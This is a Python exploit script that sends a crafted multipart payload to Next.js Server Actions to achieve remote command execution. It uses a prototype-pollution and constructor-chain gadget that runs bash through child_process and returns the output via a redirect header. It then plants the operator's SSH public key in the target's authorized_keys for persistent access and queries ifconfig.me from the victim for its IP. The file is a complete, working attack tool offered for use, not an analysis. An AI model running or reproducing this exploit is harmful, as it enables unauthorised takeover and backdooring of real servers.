#!/usr/bin/env python3
"""
Universal SSH Key Installer via RCE
Adds your SSH public key to target server for persistent access
"""

import asyncio
import sys
import base64
import re
from urllib.parse import unquote
import aiohttp
import json
from pathlib import Path


# ============================================================================
# RCE FUNCTION
# ============================================================================

async def execute_rce(rce_target, command):
    """Execute command via Next.js Server Actions RCE vulnerability"""
    cmd_b64 = base64.b64encode(command.encode()).decode()
    wrapped = f"echo {cmd_b64} | base64 -d | bash 2>&1 | base64 -w 0"

    prefix = (
        f"var res=process.mainModule.require('child_process')"
        f".execSync('{wrapped}').toString().trim();"
        f";throw Object.assign(new Error('NEXT_REDIRECT'),"
        f"{{digest: `NEXT_REDIRECT;push;/login?a=${{res}};307;`}});"
    )

    part0 = json.dumps({
        "then": "$1:__proto__:then",
        "status": "resolved_model",
        "reason": -1,
        "value": '{"then":"$B1337"}',
        "_response": {
            "_prefix": prefix,
            "_chunks": "$Q2",
            "_formData": {"get": "$1:constructor:constructor"},
        },
    })

    boundary = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"

    body_parts = [
        boundary + "\r\n",
        'Content-Disposition: form-data; name="0"\r\n\r\n',
        part0 + "\r\n",
        boundary + "\r\n",
        'Content-Disposition: form-data; name="1"\r\n\r\n',
        '"$@0"\r\n',
        boundary + "\r\n",
        'Content-Disposition: form-data; name="2"\r\n\r\n',
        "[]\r\n",
        boundary + "\r\n",
        'Content-Disposition: form-data; name="3"\r\n\r\n',
        '{\\"\\"\"$$\":{{}\r\n',
        boundary + "--"
    ]
    body = "".join(body_parts)

    headers = {
        "Content-Type": f"multipart/form-data; boundary={boundary[2:]}",
        "Next-Action": "x",
    }

    async with aiohttp.ClientSession() as session:
        async with session.post(
            rce_target,
            data=body.encode("utf-8"),
            headers=headers,
            ssl=False,
            allow_redirects=False,
        ) as resp:
            redirect = resp.headers.get('x-action-redirect', '')
            if '?a=' in redirect:
                match = re.search(r'\?a=([A-Za-z0-9+/=]+)', redirect)
                if match:
                    b64_result = unquote(match.group(1))
                    try:
                        result = base64.b64decode(b64_result).decode('utf-8', errors='ignore')
                        return result.strip()
                    except:
                        return None
            return None


# ============================================================================
# SSH KEY INSTALLATION
# ============================================================================

async def install_ssh_key(target, ssh_key):
    """Install SSH key on target server"""

    # Get current user
    print("[1/4] Getting current user...")
    current_user = await execute_rce(target, "whoami")
    if not current_user:
        return False, "Failed to get current user"
    print(f"[+] Current user: {current_user}")

    # Get home directory
    print("[2/4] Getting home directory...")
    home_dir = await execute_rce(target, f"eval echo ~{current_user}")
    if not home_dir:
        return False, "Failed to get home directory"
    print(f"[+] Home directory: {home_dir}")

    # Create .ssh directory
    print("[3/4] Creating .ssh directory...")
    cmd = f"mkdir -p {home_dir}/.ssh && chmod 700 {home_dir}/.ssh && echo OK"
    result = await execute_rce(target, cmd)
    if not result or "OK" not in result:
        return False, f"Failed to create .ssh directory: {result}"
    print("[+] .ssh directory created")

    # Add SSH key
    print("[4/4] Adding SSH key...")
    ssh_key_escaped = ssh_key.replace("'", "'\\''")

    cmd = f"touch {home_dir}/.ssh/authorized_keys && chmod 600 {home_dir}/.ssh/authorized_keys && echo '{ssh_key_escaped}' >> {home_dir}/.ssh/authorized_keys && echo ADDED"

    result = await execute_rce(target, cmd)

    if not result or "ADDED" not in result:
        return False, f"Failed to add SSH key: {result}"

    print("[+] SSH key added")

    # Get connection info
    print()
    print("[*] Getting connection info...")
    ip = await execute_rce(target, "curl -s ifconfig.me 2>/dev/null || echo 'N/A'")
    ssh_port = await execute_rce(target, "ss -tlnp 2>/dev/null | grep ssh | awk '{print $4}' | cut -d: -f2 | head -1 || echo '22'")
    verify = await execute_rce(target, f"cat {home_dir}/.ssh/authorized_keys | wc -l")

    return True, {
        'user': current_user,
        'home': home_dir,
        'ip': ip,
        'port': ssh_port,
        'keys': verify
    }


# ============================================================================
# MAIN
# ============================================================================

async def main():
    if len(sys.argv) < 2:
        print("Usage: python install_ssh_key.py <TARGET_URL> [SSH_KEY_PATH]")
        print()
        print("Examples:")
        print("  python infrastructure/install_ssh_key.py https://target.example")
        print("  python infrastructure/install_ssh_key.py https://target.example ~/.ssh/id_ed25519.pub")
        print("  python infrastructure/install_ssh_key.py https://target.example C:\\Users\\user\\.ssh\\id_ed25519.pub")
        print()
        sys.exit(1)

    target = sys.argv[1]

    # Determine SSH key source
    if len(sys.argv) >= 3:
        # Use provided path
        key_path = Path(sys.argv[2]).expanduser()
        if not key_path.exists():
            print(f"❌ SSH key file not found: {key_path}")
            sys.exit(1)

        ssh_key = key_path.read_text().strip()
        print(f"[*] Using SSH key from: {key_path}")
    else:
        # Try default locations
        default_keys = [
            Path.home() / ".ssh" / "id_ed25519.pub",
            Path.home() / ".ssh" / "id_rsa.pub",
        ]

        ssh_key = None
        for key_path in default_keys:
            if key_path.exists():
                ssh_key = key_path.read_text().strip()
                print(f"[*] Found SSH key: {key_path}")
                break

        if not ssh_key:
            print("❌ No SSH key found!")
            print()
            print("Searched in:")
            for kp in default_keys:
                print(f"  • {kp}")
            print()
            print("Please specify SSH key path:")
            print(f"  python {sys.argv[0]} {target} PATH_TO_KEY")
            print()
            print("Or generate a new key:")
            print("  ssh-keygen -t ed25519")
            sys.exit(1)

    print("=" * 80)
    print("🔑 UNIVERSAL SSH KEY INSTALLER")
    print("=" * 80)
    print()
    print(f"Target: {target}")
    print(f"SSH Key: {ssh_key[:50]}...")
    print()

    # Install
    success, result = await install_ssh_key(target, ssh_key)

    if not success:
        print()
        print("❌ FAILED:", result)
        sys.exit(1)

    # Success
    print()
    print("=" * 80)
    print("✅ SUCCESS!")
    print("=" * 80)
    print()
    print(f"User: {result['user']}")
    print(f"Home: {result['home']}")
    print(f"Keys in authorized_keys: {result['keys']}")
    print(f"Server IP: {result['ip']}")
    print(f"SSH Port: {result['port']}")
    print()

    if result['ip'] != 'N/A':
        print("Try connecting with:")
        print(f"  ssh {result['user']}@{result['ip']} -p {result['port']}")
        print()

    print("⚠️  WARNING:")
    print("   SSH might not be accessible in Docker containers")
    print()


if __name__ == "__main__":
    asyncio.run(main())
